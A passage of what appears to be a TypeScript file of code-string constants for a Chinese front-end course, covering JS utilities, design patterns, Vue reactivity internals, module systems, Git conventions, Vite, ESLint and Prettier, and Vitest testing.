function deepClone<T>(obj: T, cache = new WeakMap<object, any>()): T {
  if (typeof obj !== 'object' || obj === null) return obj        // 基元类型
  if (cache.has(obj as object)) return cache.get(obj as object)  // 循环引用
  if (obj instanceof Date) return new Date(obj) as any
  if (obj instanceof RegExp) return new RegExp(obj) as any
  if (obj instanceof Set) {
    const s = new Set(); cache.set(obj as object, s)
    obj.forEach(v => s.add(deepClone(v, cache))); return s as any
  }
  if (obj instanceof Map) {
    const m = new Map(); cache.set(obj as object, m)
    obj.forEach((v, k) => m.set(deepClone(k, cache), deepClone(v, cache))); return m as any
  }
  // 普通对象 / 数组
  const cloned: any = Array.isArray(obj) ? [] : {}
  cache.set(obj as object, cloned)
  for (const key of Reflect.ownKeys(obj as object)) {
    cloned[key] = deepClone((obj as any)[key], cache)
  }
  return cloned
}
// 测试循环引用
// const a: any = { name: 'test' }; a.self = a
// const b = deepClone(a); console.log(b.name, b.self === b) // "test", true

// ════════════════════════════════════════════
// 六、防抖 & 节流（高频面试 + 日常工作）
// ════════════════════════════════════════════

// ── 防抖：n 秒内重复触发，只执行最后一次（搜索框输入）
function debounce<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let timer: ReturnType<typeof setTimeout> | null = null
  return function (this: any, ...args: Parameters<T>) {
    if (timer) clearTimeout(timer)
    timer = setTimeout(() => { fn.apply(this, args); timer = null }, delay)
  }
}
// const onSearch = debounce((kw: string) => fetch(\`/api?q=\${kw}\`), 300)

// ── 节流：每 n 秒最多执行一次（滚动/resize/按钮防重复）
function throttle<T extends (...args: any[]) => any>(fn: T, delay: number) {
  let lastTime = 0
  return function (this: any, ...args: Parameters<T>) {
    const now = Date.now()
    if (now - lastTime >= delay) {
      fn.apply(this, args)
      lastTime = now
    }
  }
}
// window.addEventListener('scroll', throttle(() => console.log('scroll'), 200))

console.log('✅ 10.1 手写原生JS方法完成')`

const codeS10_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  10.2 常用 JS 设计模式（前端高频面试 + 实际开发）             ║
 * ║  单例 / 发布订阅 / 观察者 / 工厂 / 装饰器 / 代理              ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 单例模式 — 全局唯一实例（全局状态管理、数据库连接） ═══
class Singleton {
  private static instance: Singleton

  static getInstance(): Singleton {
    if (!Singleton.instance) {
      Singleton.instance = new Singleton()
    }
    return Singleton.instance
  }

  private constructor() {}  // 禁止外部 new
  say() { return '我是唯一的实例' }
}
// const s1 = Singleton.getInstance()
// const s2 = Singleton.getInstance()
// console.log(s1 === s2)  // true

// ═══ ② 发布订阅模式 — 解耦事件通信（EventBus、消息中间件） ═══
class EventEmitter {
  private events = new Map<string, Set<Function>>()

  on(event: string, listener: Function): this {
    if (!this.events.has(event)) this.events.set(event, new Set())
    this.events.get(event)!.add(listener)
    return this  // 链式调用
  }

  off(event: string, listener: Function): this {
    this.events.get(event)?.delete(listener)
    return this
  }

  emit(event: string, ...args: any[]): boolean {
    const listeners = this.events.get(event)
    if (!listeners || listeners.size === 0) return false
    listeners.forEach(fn => { try { fn(...args) } catch (e) { console.error(e) } })
    return true
  }

  once(event: string, listener: Function): this {
    const wrapper = (...args: any[]) => { listener(...args); this.off(event, wrapper) }
    return this.on(event, wrapper)
  }

  removeAll(event?: string): this {
    if (event) this.events.delete(event)
    else this.events.clear()
    return this
  }
}
// const bus = new EventEmitter()
// bus.on('login', user => console.log(user + ' 登录了'))
// bus.emit('login', '张三')

// ═══ ③ 观察者模式 — Subject 主动通知 Observer（区别于"发布订阅=中间人"） ═══
// 核心区别：发布订阅有「调度中心」解耦；观察者是 Subject 直接维护 Observer 列表
interface IObserver { update(data: any): void }

class Subject {
  private observers: IObserver[] = []

  subscribe(observer: IObserver): void { this.observers.push(observer) }

  unsubscribe(observer: IObserver): void {
    this.observers = this.observers.filter(o => o !== observer)
  }

  notify(data: any): void {
    this.observers.forEach(o => o.update(data))
  }
}
// class LogObserver implements IObserver {
//   update(data: any) { console.log('日志记录:', data) }
// }
// const sub = new Subject()
// sub.subscribe(new LogObserver())
// sub.notify('状态变更')

// ═══ ④ 工厂模式 — 隐藏创建细节，根据参数返回不同实例 ═══
// 场景：根据用户角色创建不同的权限对象、根据环境创建不同配置
interface IRole { getPermissions(): string[] }

class AdminRole implements IRole {
  getPermissions() { return ['create', 'read', 'update', 'delete'] }
}
class EditorRole implements IRole {
  getPermissions() { return ['read', 'update'] }
}
class ViewerRole implements IRole {
  getPermissions() { return ['read'] }
}

class RoleFactory {
  static create(role: 'admin' | 'editor' | 'viewer'): IRole {
    switch (role) {
      case 'admin':  return new AdminRole()
      case 'editor': return new EditorRole()
      case 'viewer': return new ViewerRole()
    }
  }
}
// const userRole = RoleFactory.create('editor')
// console.log(userRole.getPermissions())  // ['read', 'update']

// ═══ ⑤ 装饰器模式 — 不改变原函数，动态添加新功能 ═══
// 区分：TS 的 @decorator 是声明式语法，这里是函数式装饰器模式思想
function withLogging<T extends (...args: any[]) => any>(fn: T): T {
  return function (this: any, ...args: Parameters<T>): ReturnType<T> {
    console.log(\`[LOG] 调用 \${fn.name}，参数: \${JSON.stringify(args)}\`)
    const start = performance.now()
    const result = fn.apply(this, args)
    console.log(\`[LOG] \${fn.name} 执行耗时: \${(performance.now() - start).toFixed(2)}ms\`)
    return result
  } as T
}
function withRetry<T extends (...args: any[]) => Promise<any>>(fn: T, maxRetries = 3): T {
  return async function (this: any, ...args: Parameters<T>): Promise<ReturnType<T>> {
    for (let i = 0; i <= maxRetries; i++) {
      try { return await fn.apply(this, args) }
      catch (e) {
        if (i === maxRetries) throw e
        console.log(\`[RETRY] 第 \${i + 1} 次重试...\`)
      }
    }
    throw new Error('unreachable')
  } as T
}
// const fetchUser = withRetry(
//   withLogging(async (id: number) => {
//     const res = await fetch(\`/api/user/\${id}\`)
//     return res.json()
//   }),
//   3
// )

// ═══ ⑥ 代理模式 — Proxy 拦截对象操作（Vue3 响应式核心） ═══
// Proxy 可以拦截 get/set/has/deleteProperty/apply/construct 等 13 种操作
const raw = { count: 0, name: 'hello' }
const reactive = new Proxy(raw, {
  get(target, prop, receiver) {
    console.log(\`[Proxy GET] 读取 \${String(prop)}\`)
    return Reflect.get(target, prop, receiver)
  },
  set(target, prop, value, receiver) {
    console.log(\`[Proxy SET] 设置 \${String(prop)} = \${value}\`)
    return Reflect.set(target, prop, value, receiver)
  },
})
// reactive.count       // → 打印 "[Proxy GET] 读取 count"
// reactive.count = 10  // → 打印 "[Proxy SET] 设置 count = 10"

// ═══ 模式对比总结 ═══
// 发布订阅 vs 观察者：前者有 EventBus 中间人解耦，后者 Subject 直接管理
// 装饰器 vs 代理：  前者增强已有函数/对象，后者拦截底层操作
// 工厂 vs 单例：    前者按需创建不同实例，后者保证全局唯一
// 代理 = Vue3 响应式的基石！（next: 10.3）

console.log('✅ 10.2 6种设计模式完成')`

const codeS10_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  10.3 手写简易数据响应式原理 — Vue 响应式前置基础             ║
 * ║  从 Object.defineProperty（Vue2）→ Proxy（Vue3）演变         ║
 * ║  理解：为什么 Vue 数据变了视图就自动更新？                     ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ════════════════════════════════════════════
// 一、响应式核心概念
// ════════════════════════════════════════════
// 响应式的本质 = 数据劫持 + 依赖收集 + 派发更新
//  ① 数据劫持：拦截数据的 get/set（读/写）
//  ② 依赖收集：谁读了数据 → 记录下来（get 时收集）
//  ③ 派发更新：数据变了 → 通知所有依赖者重新执行（set 时触发）


// ════════════════════════════════════════════
// 二、Vue2 方式：Object.defineProperty
// ════════════════════════════════════════════

// ── 核心原理 ──
// Object.defineProperty(obj, key, { get, set })
// 在 get 中收集依赖，在 set 中触发更新

interface Dep {  // "依赖" — 一个副作用函数
  update(): void
}

class Watcher implements Dep {
  constructor(private fn: () => void) {}
  update() { this.fn() }
}

// 全局变量：当前正在收集的依赖
let currentWatcher: Watcher | null = null

function observeObject(obj: Record<string, any>): Record<string, any> {
  if (typeof obj !== 'object' || obj === null) return obj

  const deps = new Map<string, Set<Watcher>>()  // key → 依赖集合

  for (const key of Object.keys(obj)) {
    let val = obj[key]
    // 递归处理嵌套对象
    if (typeof val === 'object' && val !== null) {
      observeObject(val)
    }

    Object.defineProperty(obj, key, {
      get() {
        // 有 watcher 正在收集 → 注册依赖
        if (currentWatcher) {
          if (!deps.has(key)) deps.set(key, new Set())
          deps.get(key)!.add(currentWatcher)
        }
        return val
      },
      set(newVal) {
        if (newVal === val) return
        val = newVal
        // 值变了 → 通知所有依赖更新
        deps.get(key)?.forEach(w => w.update())
      }
    })
  }
  return obj
}

// ── 使用演示 ──
const stateV2 = observeObject({ count: 0, name: 'Vue2' })

// 注册一个"副作用"（类似 Vue 的 render / computed）
// function watch(fn: () => void) {
//   const w = new Watcher(fn)
//   currentWatcher = w
//   fn()  // 首次执行，触发 get → 收集依赖
//   currentWatcher = null
// }

// watch(() => console.log(\`渲染: count=\${stateV2.count}\`))
// 输出：渲染: count=0

// stateV2.count = 1
// 输出：渲染: count=1  （数据变 → 自动重新执行！）

// ── defineProperty 的缺陷 ──
// ① 无法检测对象属性的添加/删除 → 需要 Vue.set/Vue.delete
// ② 无法检测数组索引赋值和 length 修改 → 需要重写数组方法
// ③ 需要递归遍历对象每个属性，性能开销大
// ④ 无法拦截 Map/Set 等新数据结构


// ════════════════════════════════════════════
// 三、Vue3 方式：Proxy（更好的方案）
// ════════════════════════════════════════════

// ── Proxy 优势 ──
// ① 拦截整个对象，不用遍历每个属性（惰性代理）
// ② 能检测属性添加/删除
// ③ 原生支持数组操作
// ④ 可以拦截 13 种操作（get/set/has/deleteProperty/ownKeys/apply/construct...）

type Effect = () => void

function reactive<T extends object>(target: T): T {
  // 依赖映射：target → key → Set<Effect>
  const targetMap = new WeakMap<object, Map<string | symbol, Set<Effect>>>()

  let activeEffect: Effect | null = null

  function track(target: object, key: string | symbol) {
    if (!activeEffect) return
    if (!targetMap.has(target)) targetMap.set(target, new Map())
    const keyMap = targetMap.get(target)!
    if (!keyMap.has(key)) keyMap.set(key, new Set())
    keyMap.get(key)!.add(activeEffect)
  }

  function trigger(target: object, key: string | symbol) {
    targetMap.get(target)?.get(key)?.forEach(effect => effect())
  }

  return new Proxy(target, {
    get(target, prop, receiver) {
      track(target, prop)  // 读 → 收集依赖
      const result = Reflect.get(target, prop, receiver)
      // 惰性深度代理：访问到深层对象时才递归创建响应式
      if (typeof result === 'object' && result !== null) {
        return reactive(result as object)
      }
      return result
    },
    set(target, prop, value, receiver) {
      const oldVal = Reflect.get(target, prop, receiver)
      const result = Reflect.set(target, prop, value, receiver)
      if (oldVal !== value) {
        trigger(target, prop) // 写 → 触发更新
      }
      return result
    },
  })
}

// ── 注册副作用的 watchEffect ──
// function watchEffect(fn: Effect) {
//   activeEffect = fn
//   fn()  // 立即执行 → 触发 get → 收集依赖
//   activeEffect = null
// }

// ── 完整使用演示 ──
const state = reactive({
  count: 0,
  user: { name: '张三', age: 28 },
  tags: ['学习', '编程']
})

// watchEffect(() => {
//   console.log(\`【渲染】count = \${state.count}\`)
// })
// // 输出：【渲染】count = 0

// state.count = 1
// // 输出：【渲染】count = 1   ← 数据变了，自动重新执行！

// state.count = 2
// // 输出：【渲染】count = 2

// watchEffect(() => {
//   console.log(\`【渲染】用户名: \${state.user.name}\`)
// })
// // 输出：【渲染】用户名: 张三

// state.user.name = '李四'
// // 输出：【渲染】用户名: 李四   ← 深层嵌套也生效！


// ════════════════════════════════════════════
// 四、Vue2 defineProperty vs Vue3 Proxy 对比
// ════════════════════════════════════════════
//
//            defineProperty（Vue2）       Proxy（Vue3）
// ────────────────────────────────────────────────────
// 拦截范围    单个属性                     整个对象（13种操作）
// 新增属性    ❌ 检测不到（需 $set）       ✅ 自动检测
// 删除属性    ❌ 检测不到（需 $delete）    ✅ deleteProperty 拦截
// 数组        ❌ 需重写 7 个方法            ✅ 原生支持
// 性能        遍历所有属性（递归）         惰性代理（按需）
// Map/Set     ❌ 不支持                    ✅ 原生支持
// 兼容性      IE9+（ES5）                  ES6+（无法 polyfill）

// ════════════════════════════════════════════
// 五、ref 的实现原理（Vue3 的 .value 包装）
// ════════════════════════════════════════════
// ref 用于包装基本类型值（Proxy 只能代理对象）

class RefImpl<T> {
  private _value: T
  private deps = new Set<Effect>()

  constructor(value: T) {
    this._value = value
  }

  get value(): T {
    // 依赖收集
    if (activeEffect) this.deps.add(activeEffect)
    return this._value
  }

  set value(newVal: T) {
    if (newVal !== this._value) {
      this._value = newVal
      this.deps.forEach(effect => effect())  // 派发更新
    }
  }
}

function ref<T>(value: T): RefImpl<T> {
  return new RefImpl(value)
}

// const count = ref(0)
// watchEffect(() => console.log(\`count = \${count.value}\`))
// // 输出：count = 0
// count.value = 5
// // 输出：count = 5

// ════════════════════════════════════════════
// 六、computed 的实现原理
// ════════════════════════════════════════════
// computed = 懒执行的 watchEffect + 缓存

class ComputedRef<T> {
  private _value!: T
  private _dirty = true  // 脏标记：是否需要重新计算
  private deps = new Set<Effect>()

  constructor(private getter: () => T) {}

  get value(): T {
    if (this._dirty) {
      this._dirty = false
      this._value = this.getter()
    }
    return this._value
  }
}
// const doubled = new ComputedRef(() => state.count * 2)
// console.log(doubled.value)  // 首次计算
// console.log(doubled.value)  // 走缓存！

console.log('✅ 10.3 响应式原理（objectDefineProperty → Proxy → ref → computed）完成')
console.log('✅ 阶段10 三合一：手写API + 设计模式 + 响应式原理')`

// ==================== 阶段 11：JS 工程化体系 代码常量 ====================

const codeS11_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  11.1 模块化发展史 — IIFE → CommonJS → AMD → UMD → ES Module  ║
 * ║  理解每种方案为什么出现、解决了什么问题                          ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 石器时代：全局变量 + 命名冲突（1995-2002） ═══
// // a.js
// var count = 0
// function add() { count++ }
//
// // b.js
// var count = 100   // 💥 命名冲突！覆盖了 a.js 的 count
// function add() {} // 💥 函数覆盖！
//
// 问题：所有脚本共享全局作用域，无隔离、依赖关系不明确


// ═══ ② IIFE — 立即执行函数表达式（Immediately Invoked Function Expression） ═══
// 核心思想：利用函数作用域隔离变量，返回对外接口
const moduleA = (function () {
  let count = 0  // 私有变量，外部无法直接访问
  function add() { count++ }
  function get() { return count }
  return { add, get }  // 只暴露需要的方法
})()
moduleA.add()
console.log('IIFE 模块:', moduleA.get()) // 1
// console.log(moduleA.count)  // undefined ← 变量被隔离了！

// ── IIFE 优缺点 ──
// ✅ 解决了全局命名冲突
// ❌ 仍需要手动管理 <script> 顺序（依赖关系靠猜测）
// ❌ 无法按需加载，全部提前加载


// ═══ ③ CommonJS — Node.js 默认模块系统（2009） ═══
// 特点：同步加载（服务端本地文件读取极快）、运行时加载、值拷贝
//
// ── 导出 ──
// // math.js
// function add(a, b) { return a + b }
// module.exports = { add }    // 或 exports.add = add
//
// ── 导入 ──
// // app.js
// const { add } = require('./math')
// console.log(add(1, 2))  // 3
//
// ── 模块缓存：require 同一模块只执行一次 ──
// 第二次 require('./math') 直接从缓存返回，不再执行
//
// ── 模块查找顺序（以 require('./utils') 为例） ──
// ① ./utils.js    ② ./utils.json    ③ ./utils/index.js
//
// ✅ 服务端模块化标准，npm 生态基础
// ❌ 浏览器不兼容（同步加载会阻塞页面）
// ❌ 输出值的拷贝（模块内部变化不影响外部已导入的值）


// ═══ ④ AMD（Asynchronous Module Definition）— RequireJS（2009） ═══
// 特点：异步加载、依赖前置、浏览器友好
//
// ── 定义模块 ──
// define('math', [], function () {
//   return { add: (a, b) => a + b }
// })
//
// ── 使用模块 ──
// require(['math'], function (math) {
//   console.log(math.add(1, 2))  // 3
// })
//
// ✅ 浏览器异步加载，不阻塞页面
// ❌ 语法复杂，依赖数组写起来繁琐


// ═══ ⑤ UMD（Universal Module Definition）— 兼容 CJS + AMD + 全局（2014） ═══
// 核心：同时判断 CJS、AMD、全局环境
// (function (root, factory) {
//   if (typeof define === 'function' && define.amd) {
//     define([], factory)          // AMD
//   } else if (typeof module === 'object' && module.exports) {
//     module.exports = factory()   // CommonJS
//   } else {
//     root.myLib = factory()       // 全局变量
//   }
// })(this, function () {
//   return { hello: function () { return 'Hello UMD!' } }
// })
//
// ✅ 兼容所有环境（库开发者最爱，如 jQuery/Lodash）
// ❌ 代码冗余、包体积大


// ═══ ⑥ ES Module（ES2015）— 现代标准 ★ 当前主流 ═══
// 特点：静态导入导出、编译时分析、Tree Shaking、原生浏览器支持

// ── 命名导出（一个文件可多次导出） ──
// // utils.ts
// export const PI = 3.14
// export function add(a: number, b: number) { return a + b }
// export class Calculator { /* ... */ }

// ── 默认导出（一个文件一个默认导出） ──
// // main.ts
// export default function greet(name: string) { return \`Hello \${name}\` }

// ── 导入方式 ──
// import { add, PI } from './utils'       // 命名导入
// import * as utils from './utils'        // 命名空间导入
// import greet from './main'              // 默认导入
// import greet, { add } from './main'      // 混合导入
// import type { Config } from './types'   // 仅类型导入（TS，编译后消失）

// ── 动态导入（按需加载，返回 Promise） ──
// const module = await import('./heavy-module.js')
// module.doHeavyWork()

// ── ESM vs CommonJS 核心区别 ──
// ESM: 编译时确定依赖 → 静态分析 → 支持 Tree Shaking
// CJS: 运行时确定依赖 → 动态 require → 不支持 Tree Shaking
// ESM: 输出值的「引用」（模块内部变了，外部跟着变）
// CJS: 输出值的「拷贝」（导入后是快照，内部变了不影响）
// ESM: .mjs / package.json type:module / <script type="module">
// CJS: .cjs / package.json 默认 / require()

// ═══ 演进路线总结 ═══
// 全局变量 → IIFE(隔离) → CJS(服务端) / AMD(浏览器) → UMD(兼容) → ESM(统一标准)
// 趋势：从「手动管理依赖」→「编译时静态分析」→「Tree Shaking 优化」

console.log('✅ 11.1 模块化发展史完成')`

const codeS11_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  11.2 Git 版本管理规范                                        ║
 * ║  仓库提交规范（Conventional Commits）+ 分支管理策略              ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① Conventional Commits 规范（约定式提交） ═══
// 提交信息格式: <type>(<scope>): <description>
//
// ── 常用 type ──
// feat:      新功能     feat(auth): add login page
// fix:       修复 bug   fix(api): correct token refresh
// docs:      文档更新   docs(readme): update install guide
// style:     代码格式   style(utils): fix lint errors
// refactor:  重构       refactor(store): extract user module
// perf:      性能优化   perf(query): reduce render times
// test:      测试       test(login): add unit tests
// chore:     杂项       chore(deps): update vite to 6.x
// ci:        持续集成   ci: add github actions workflow
// build:     构建系统   build: switch to tsup
//
// ── 示例 ──
// git commit -m "feat(auth): add JWT token refresh mechanism"
// git commit -m "fix(api): resolve 401 in production mode"
// git commit -m "refactor(store): migrate userStore to composition API"
//
// ── 破坏性变更 ──
// 在 footer 中添加 "BREAKING CHANGE:"
// git commit -m "feat(api)!: drop support for legacy v1 API
// BREAKING CHANGE: All v1 endpoints are removed"


// ═══ ② 常用 Git Flow 分支模型 ═══
// ── 主分支 ──
// main / master    生产环境代码（只接受 PR/MR 合并）
// develop          开发主干（功能分支从这里拉出）
//
// ── 辅助分支 ──
// feature/xxx      功能分支（从 develop 拉，合并回 develop）
//   git checkout -b feature/user-crud develop
//   # ... 开发 ...
//   git push origin feature/user-crud
//   # → 创建 PR → Code Review → 合并到 develop
//
// hotfix/xxx       紧急修复分支（从 main 拉，合并回 main + develop）
//   git checkout -b hotfix/login-crash main
//   # ... 修复 ...
//   git checkout main && git merge hotfix/login-crash
//   git checkout develop && git merge hotfix/login-crash
//
// release/xxx      发布分支（从 develop 拉，合并回 main + develop）
//   git checkout -b release/v1.2.0 develop
//   # ... 测试、修小 bug ...
//   git checkout main && git merge release/v1.2.0
//   git tag v1.2.0  # 打标签
//   git checkout develop && git merge release/v1.2.0

// ═══ ③ 团队协作规范 ═══
// ── 分支命名 ──
// feature/<任务ID>-<简短描述>  例: feature/JIRA-123-user-login
// hotfix/<日期>-<简短描述>     例: hotfix/2026-07-29-login-fix
// release/<版本号>              例: release/v2.0.0
//
// ── 常用 Git 命令 ──
// git status             查看工作区状态
// git fetch --all        拉取所有远程更新
// git rebase develop     变基到 develop（保持历史线性）
// git stash              暂存当前修改
// git cherry-pick <hash> 挑选某个提交到当前分支
// git log --oneline -10  查看最近 10 条提交
// git diff HEAD~1        查看最近一次提交的改动

// ═══ ④ 版本号规范（语义化版本 SemVer） ═══
// MAJOR.MINOR.PATCH（主版本.次版本.修订号）
// v2.3.1 → 2=主版本, 3=次版本, 1=修订号
//
// MAJOR: 不兼容的 API 修改（BREAKING CHANGE）
// MINOR: 向下兼容的新功能
// PATCH: 向下兼容的 bug 修复
//
// 前置版本: v1.0.0-alpha, v1.0.0-beta.1, v1.0.0-rc.2

console.log('✅ 11.2 Git 规范完成')`

const codeS11_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  11.3 Vite 构建工具 — 原理、配置、环境变量、打包                ║
 * ║  下一代前端构建工具，开发体验质的飞跃                           ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① Vite 核心原理 ═══
// 传统打包器（Webpack）：启动时打包全部 → 慢
// Vite：利用浏览器原生 ES Module，按需编译 → 快
//
// 开发模式（Dev）:
//   ┌─────────┐  ES Module 请求  ┌──────────────┐
//   │ 浏览器  │  ──────────────→  │ Vite Dev Server│
//   │         │  ←── 编译后的模块  │ (esbuild预构建+即时编译)│
//   └─────────┘                  └──────────────┘
//   请求哪个文件 → 只编译那个文件（即时编译速度极快！）
//
// 生产构建（Build）:
//   使用 Rollup 打包（Tree Shaking + 代码分割 + 压缩）
//
// ── 预构建（Pre-bundling） ──
//   首次启动时，esbuild 将 node_modules 中的 CJS/UMD
//   转为 ESM 并缓存到 node_modules/.vite/
//   esbuild 是用 Go 写的，打包速度比 JS 快 10-100 倍！


// ═══ ② vite.config.ts 完整配置 ═══
// import { defineConfig, loadEnv } from 'vite'
// import vue from '@vitejs/plugin-vue'
// import path from 'path'
//
// export default defineConfig(({ mode }) => {
//   const env = loadEnv(mode, process.cwd(), '')
//   return {
//     // ── 插件 ──
//     plugins: [vue()],
//
//     // ── 路径别名（对应 tsconfig paths） ──
//     resolve: {
//       alias: { '@': path.resolve(__dirname, 'src') }
//     },
//
//     // ── 开发服务器 ──
//     server: {
//       port: 5173,
//       host: true,          // 局域网可访问
//       open: true,          // 自动打开浏览器
//       proxy: {             // 代理 API 请求
//         '/api': {
//           target: 'http://localhost:3000',
//           changeOrigin: true,
//           rewrite: (p) => p.replace(/^\\/api/, '')
//         }
//       }
//     },
//
//     // ── 构建配置 ──
//     build: {
//       outDir: 'dist',
//       sourcemap: false,         // 生产不需要 sourcemap
//       chunkSizeWarningLimit: 500,
//       rollupOptions: {
//         output: {
//           // 分包策略：把第三方库单独打包
//           manualChunks: {
//             vue: ['vue', 'vue-router', 'pinia'],
//             vendor: ['axios', 'lodash-es']
//           }
//         }
//       }
//     }
//   }
// })


// ═══ ③ 环境变量 ═══
// ── 文件约定 ──
// .env                  # 所有模式共用
// .env.development      # 开发模式（vite/npx vite dev）
// .env.production       # 生产模式（vite build）
//
// ── 变量命名 ──
// 必须以 VITE_ 开头才能被客户端访问
// VITE_API_BASE_URL = http://localhost:3000/api
// VITE_APP_TITLE = My Vue3 App
//
// ── 使用方式 ──
// import.meta.env.VITE_API_BASE_URL   // 类型安全！
// import.meta.env.MODE                // 'development' | 'production'
// import.meta.env.DEV                 // boolean
// import.meta.env.PROD                // boolean


// ═══ ④ Vite 性能优化技巧 ═══
// 1. Tree Shaking：用 ESM 导入（不要 import *），未引用的导出会被自动删除
// 2. 代码分割（Code Splitting）：
//    const HeavyComp = defineAsyncComponent(() => import('./Heavy.vue'))
// 3. 条件编译：
//    if (import.meta.env.DEV) { /* 只在开发环境执行的代码 */ }
// 4. CSS 分割：
//    build.cssCodeSplit: true → 按需加载 CSS
// 5. 图片优化：
//    小图用 import 得到 base64 url，大图放 public/ 目录

console.log('✅ 11.3 Vite 构建工具完成')`

const codeS11_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  11.4 ESLint + Prettier — 代码规范自动校验 + 格式化            ║
 * ║  团队协作中保持代码风格统一，减少 code review 心智负担          ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① ESLint vs Prettier 分工 ═══
// ESLint  → 代码质量（未使用变量、潜在 bug、最佳实践）
// Prettier → 代码格式（缩进、引号、尾逗号、换行）
// 两者互补不冲突 — 通过 eslint-config-prettier 关闭冲突规则


// ═══ ② ESLint 核心配置 ═══
// 配置文件: .eslintrc.cjs 或 eslint.config.js（扁平化配置，推荐）
//
// // eslint.config.js（ESLint 9+ 扁平化配置）
// import js from '@eslint/js'
// import tseslint from 'typescript-eslint'
// import vue from 'eslint-plugin-vue'
//
// export default tseslint.config(
//   js.configs.recommended,
//   ...tseslint.configs.recommended,
//   ...vue.configs['flat/recommended'],
//   {
//     rules: {
//       // ═══ TS 相关 ═══
//       '@typescript-eslint/no-unused-vars': ['warn', { argsIgnorePattern: '^_' }],
//       '@typescript-eslint/no-explicit-any': 'warn',       // 禁止 any
//       '@typescript-eslint/consistent-type-imports': 'error',
//
//       // ═══ Vue 相关 ═══
//       'vue/multi-word-component-names': 'off',
//       'vue/require-default-prop': 'off',
//       'vue/no-v-html': 'warn',
//
//       // ═══ 通用 ═══
//       'no-console': 'warn',       // 保留 console.log 改为 warn
//       'no-debugger': 'error',
//       'prefer-const': 'error',
//       'eqeqeq': ['error', 'always'],  // 必须用 ===
//       'curly': ['error', 'multi-line'],
//     }
//   }
// )


// ═══ ③ Prettier 配置 ═══
// 文件: .prettierrc.json
// {
//   "semi": false,              // 行尾不加分号
//   "singleQuote": true,        // 单引号
//   "tabWidth": 2,              // 缩进 2 空格
//   "trailingComma": "all",     // 尾逗号（ES5+）
//   "printWidth": 100,          // 超过 100 字符换行
//   "bracketSpacing": true,     // { foo: bar }
//   "arrowParens": "always",    // 箭头函数参数加括号 (x) => x
//   "endOfLine": "lf"           // LF 换行符
// }


// ═══ ④ package.json scripts 集成 ═══
// {
//   "scripts": {
//     "lint": "eslint src --ext .vue,.ts,.js --fix",
//     "format": "prettier --write 'src/**/*.{vue,ts,js,css,json}'",
//     "check": "npm run lint && npm run format"
//   }
// }

// ═══ ⑤ VS Code 保存自动格式化 ═══
// .vscode/settings.json
// {
//   "editor.formatOnSave": true,
//   "editor.codeActionsOnSave": {
//     "source.fixAll.eslint": "explicit"  // 保存时 ESLint 自动修复
//   },
//   "eslint.validate": ["vue", "ts", "js"],
//   "[vue]": { "editor.defaultFormatter": "esbenp.prettier-vscode" },
//   "[typescript]": { "editor.defaultFormatter": "esbenp.prettier-vscode" }
// }

// ═══ ⑥ npm 安装依赖 ═══
// npm i -D eslint @eslint/js typescript-eslint eslint-plugin-vue prettier eslint-config-prettier

console.log('✅ 11.4 ESLint + Prettier 完成')`

const codeS11_5 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  11.5 单元测试基础 — Vitest 编写 JS 工具函数测试              ║
 * ║  测试不是负担，是重构的底气                                     ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 为什么选 Vitest？ ═══
// ✓ 与 Vite 共享配置（无需额外配置 vitest.config.ts）
// ✓ 极速 HMR（修改测试代码热更新）
// ✓ 兼容 Jest API（describe/it/expect 语法，学习成本低）
// ✓ TypeScript 原生支持
// ✓ 内置覆盖率（c8/istanbul）


// ═══ ② 安装与配置 ═══
// npm i -D vitest
//
// // vite.config.ts（Zero-config 开箱即用）
// /// <reference types="vitest" />
// export default defineConfig({
//   test: {
//     globals: true,         // 全局引入 describe/it/expect
//     environment: 'node',   // node | jsdom | happy-dom
//     coverage: {
//       provider: 'v8',
//       reporter: ['text', 'json', 'html'],
//     },
//   }
// })
//
// // package.json
// { "scripts": { "test": "vitest", "test:coverage": "vitest --coverage" } }


// ═══ ③ 测试文件组织 ═══
// src/
// ├── utils/
// │   ├── format.ts          # 源代码
// │   ├── __tests__/
// │   │   └── format.test.ts # 测试文件（或 format.spec.ts）
// │   └── storage.ts
// ├── composables/
// │   └── __tests__/
// │       └── useDebounce.test.ts

// ═══ ④ 实战示例：测试 format.ts ═══

// ── 被测代码 ──
// // src/utils/format.ts
// export function formatPrice(cents: number): string {
//   return \\\`¥\\\${(cents / 100).toFixed(2)}\\\`
// }
// export function truncate(str: string, maxLen: number): string {
//   if (str.length <= maxLen) return str
//   return str.slice(0, maxLen) + '...'
// }
// export function parseQueryString(query: string): Record<string, string> {
//   const params = new URLSearchParams(query)
//   const result: Record<string, string> = {}
//   params.forEach((v, k) => { result[k] = v })
//   return result
// }

// ── 测试代码 ──
// // src/utils/__tests__/format.test.ts
// import { describe, it, expect, beforeEach } from 'vitest'
// import { formatPrice, truncate, parseQueryString } from '../format'
//
// describe('formatPrice', () => {
//   it('100 分应该格式化为 ¥1.00', () => {
//     expect(formatPrice(100)).toBe('¥1.00')
//   })
//   it('0 分应该格式化为 ¥0.00', () => {
//     expect(formatPrice(0)).toBe('¥0.00')
//   })
//   it('99999 分应该格式化为 ¥999.99', () => {
//     expect(formatPrice(99999)).toBe('¥999.99')
//   })
//   it('负数应正确处理', () => {
//     expect(formatPrice(-500)).toBe('¥-5.00')
//   })
// })
//
// describe('truncate', () => {
//   it('短文本不应截断', () => {
//     expect(truncate('hello', 10)).toBe('hello')
//   })
//   it('长文本应截断并加省略号', () => {
//     expect(truncate('hello world', 5)).toBe('hello...')
//   })
//   it('正好等于 maxLen 不应截断', () => {
//     expect(truncate('hello', 5)).toBe('hello')
//   })
// })
//
// describe('parseQueryString', () => {
//   it('应正确解析单参数', () => {
